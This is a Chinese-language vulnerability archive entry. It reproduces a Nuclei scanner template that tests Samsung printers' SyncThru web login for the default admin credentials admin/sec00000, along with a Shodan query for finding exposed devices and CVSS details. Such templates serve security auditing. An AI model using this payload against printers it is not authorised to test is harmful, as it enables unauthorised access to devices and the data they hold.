---
title: 'samsung-printer-default-login: Samsung Printer - Default Login'
cve: ''
severity: 高危
type: ''
vendor: samsung
product: Samsung Printer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/samsung/samsung-printer-default-login.yaml
biupoc_url: https://poc.biu.life/ti/DobZZITmYvvC5uVmQvFv6V-maDtU1P4Ic0IHy7Sv26XPxskaf4-qQ19dOSlTbyzzCXIs4allGZlH3WJkmLi1Wwgd2f6iIuY
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/samsung/samsung-printer-default-login.yaml
- https://s4e.io/tools/samsung-printer-default-login-scanner
- https://support.hp.com/us-en/document/c05591673
- https://www.hardreset.info/devices/samsung/samsung-printers/faq/default-login/default-login/
- https://printeronkb.eprintit.com/articles/86292-what-are-the-default-admin-credentials-for-samsung-printers-c06683755
- https://support.hp.com/us-en/document/c05591645
- https://www.printmash.co.uk/LogCred/SamsungPass.html
---

# samsung-printer-default-login: Samsung Printer - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DobZZITmYvvC5uVmQvFv6V-maDtU1P4Ic0IHy7Sv26XPxskaf4-qQ19dOSlTbyzzCXIs4allGZlH3WJkmLi1Wwgd2f6iIuY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Samsung Printer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Samsung printers contain a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: samsung-printer-default-login

info:
  name: Samsung Printer - Default Login
  author: gy741
  severity: high
  description: |
    Samsung printers contain a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://support.hp.com/gb-en/document/c05591673
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:h:samsung:scx-6555n:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"SyncThru Web Service"
    product: scx-6555n
    vendor: samsung
  tags: default-login,iot,samsung,printer,intrusive,vuln

http:
  - raw:
      - |
        POST /sws/app/gnb/login/login.jsp HTTP/1.1
        Host: {{Hostname}}

        Authentication=Basic {{base64(username + ':' + password)}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - sec00000

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "success: true"
          - "passwordExpiration"
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009207c53654561f0a33b3d320b37a128740883c667165dc29d54c457fbc3950690220450583d5bcf6db13297b7e509f235253a48e0d5310fa2abf3d5ae19d59fb2b33:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_samsung-printer-default-login-samsung-printer-default-login.yaml`](../../pocs/2025/2025_samsung-printer-default-login-samsung-printer-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/samsung/samsung-printer-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/samsung/samsung-printer-default-login.yaml
- https://s4e.io/tools/samsung-printer-default-login-scanner
- https://support.hp.com/us-en/document/c05591673
- https://www.hardreset.info/devices/samsung/samsung-printers/faq/default-login/default-login/
- https://printeronkb.eprintit.com/articles/86292-what-are-the-default-admin-credentials-for-samsung-printers-c06683755
- https://support.hp.com/us-en/document/c05591645
- https://www.printmash.co.uk/LogCred/SamsungPass.html
